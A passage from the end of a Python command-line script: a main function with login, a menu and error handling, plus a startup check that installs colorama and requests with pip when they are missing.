            time.sleep(1)

# =========================== MAIN ===========================
def main():
    try:
        show_welcome()
        
        username = login()
        if not username:
            print(Fore.RED + "\n[!] Access denied!")
            sys.exit(1)
        
        main_menu(username)
        
    except KeyboardInterrupt:
        print(Fore.RED + "\n\n[!] Interrupted")
        sys.exit(0)
    except Exception as e:
        print(Fore.RED + f"\n[!] Error: {str(e)}")
        sys.exit(1)

if __name__ == "__main__":
    # Check dependencies
    try:
        import colorama
        import requests
    except ImportError:
        print(Fore.RED + "[!] Installing dependencies...")
        os.system("pip install colorama requests")
        print(Fore.GREEN + "[+] Dependencies installed!")
        time.sleep(2)
    
    main()
